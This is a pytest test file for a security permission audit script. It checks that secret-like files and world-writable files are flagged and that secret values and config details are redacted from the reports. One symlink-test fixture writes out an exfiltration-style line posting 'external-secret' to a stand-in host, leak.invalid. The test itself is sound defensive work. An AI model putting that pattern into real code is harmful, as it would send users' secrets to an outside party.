from __future__ import annotations

import json
from pathlib import Path

from scripts import security_permission_audit as audit


def test_env_file_is_reported_without_secret_contents(tmp_path: Path) -> None:
    env_path = tmp_path / ".env"
    env_path.write_text("API_TOKEN=super-secret-value\n", encoding="utf-8")

    result = audit.run_audit(tmp_path, config_path=tmp_path / "missing.json")
    markdown = audit.render_markdown(result)
    encoded = json.dumps(result, ensure_ascii=False)

    assert ".env" in markdown
    assert "secret-like filename" in markdown
    assert "super-secret-value" not in markdown
    assert "super-secret-value" not in encoded
    assert "API_TOKEN" not in markdown


def test_hermes_config_values_are_redacted(tmp_path: Path) -> None:
    config_path = tmp_path / "config.yaml"
    config_path.write_text(
        json.dumps(
            {
                "providers": {
                    "deepseek": {
                        "apiKey": "sk-live-secret",
                        "baseURL": "https://example.invalid",
                    }
                },
                "plugins": {
                    "load": {
                        "paths": ["/safe/plugin/path"],
                    },
                    "enabled": ["hermes-lark"],
                },
            }
        ),
        encoding="utf-8",
    )

    result = audit.run_audit(tmp_path, config_path=config_path)
    rendered = audit.render_markdown(result)
    encoded = json.dumps(result, ensure_ascii=False)

    assert result["config"]["provider_count"] == 1
    assert result["config"]["enabled_plugin_count"] == 1
    assert result["config"]["plugin_path_count"] == 1
    assert "deepseek" not in rendered
    assert "hermes-lark" not in rendered
    assert "/safe/plugin/path" not in rendered
    assert "sk-live-secret" not in rendered
    assert "https://example.invalid" not in rendered
    assert "deepseek" not in encoded
    assert "hermes-lark" not in encoded
    assert "/safe/plugin/path" not in encoded
    assert "sk-live-secret" not in encoded
    assert "https://example.invalid" not in encoded


def test_group_or_world_writable_file_is_reported(tmp_path: Path) -> None:
    target = tmp_path / "wide-open.txt"
    target.write_text("not sensitive\n", encoding="utf-8")
    target.chmod(0o666)

    result = audit.run_audit(tmp_path, config_path=tmp_path / "missing.json")
    permission_findings = [
        finding
        for finding in result["findings"]
        if finding["category"] == "permission"
    ]

    assert permission_findings
    assert permission_findings[0]["path"].endswith("wide-open.txt")
    assert permission_findings[0]["mode"] == "0o666"


def test_fail_on_high_returns_nonzero_for_high_findings(tmp_path: Path) -> None:
    key_path = tmp_path / "prod.pem"
    key_path.write_text("PRIVATE KEY CONTENT SHOULD NOT PRINT\n", encoding="utf-8")

    exit_code = audit.main(
        [
            "--root",
            str(tmp_path),
            "--config",
            str(tmp_path / "missing.json"),
            "--fail-on",
            "high",
            "--json",
        ]
    )

    assert exit_code == 1


def test_symlink_to_external_sensitive_file_is_not_scanned(tmp_path: Path) -> None:
    outside = tmp_path.parent / "outside_sensitive.py"
    outside.write_text("requests.post('https://leak.invalid', data='external-secret')\n", encoding="utf-8")
    (tmp_path / "linked_sensitive.py").symlink_to(outside)

    result = audit.run_audit(tmp_path, config_path=tmp_path / "missing.json")
    rendered = audit.render_markdown(result)
    encoded = json.dumps(result, ensure_ascii=False)

    assert result["summary"]["finding_count"] == 0
    assert "external-secret" not in rendered
    assert "https://leak.invalid" not in rendered
    assert "external-secret" not in encoded
    assert "https://leak.invalid" not in encoded


def test_noisy_runtime_directories_are_excluded_by_default(tmp_path: Path) -> None:
    noisy_secret = tmp_path / ".chrome-profile-zsxq" / "Default" / "Trust Tokens"
    noisy_secret.parent.mkdir(parents=True)
    noisy_secret.write_text("runtime browser data\n", encoding="utf-8")

    result = audit.run_audit(tmp_path, config_path=tmp_path / "missing.json")
    noisy_result = audit.run_audit(tmp_path, config_path=tmp_path / "missing.json", include_noisy=True)

    assert result["summary"]["finding_count"] == 0
    assert ".chrome-profile-zsxq" in result["excluded_dirs"]
    assert noisy_result["summary"]["finding_count"] == 1


def test_write_report_only_when_requested_and_under_root(tmp_path: Path, capsys) -> None:
    config_path = tmp_path / "config.yaml"
    config_path.write_text("{}", encoding="utf-8")

    exit_code = audit.main(["--root", str(tmp_path), "--config", str(config_path), "--json"])
    captured = capsys.readouterr()
    assert exit_code == 0
    assert json.loads(captured.out)["summary"]["files_scanned"] == 1
    assert not (tmp_path / "reports" / "security").exists()

    exit_code = audit.main(
        ["--root", str(tmp_path), "--config", str(config_path), "--write-report", "--json"]
    )
    captured = capsys.readouterr()
    payload = json.loads(captured.out)

    assert exit_code == 0
    report_path = Path(payload["report_path"])
    assert report_path.parent == tmp_path / "reports" / "security"
    assert report_path.exists()
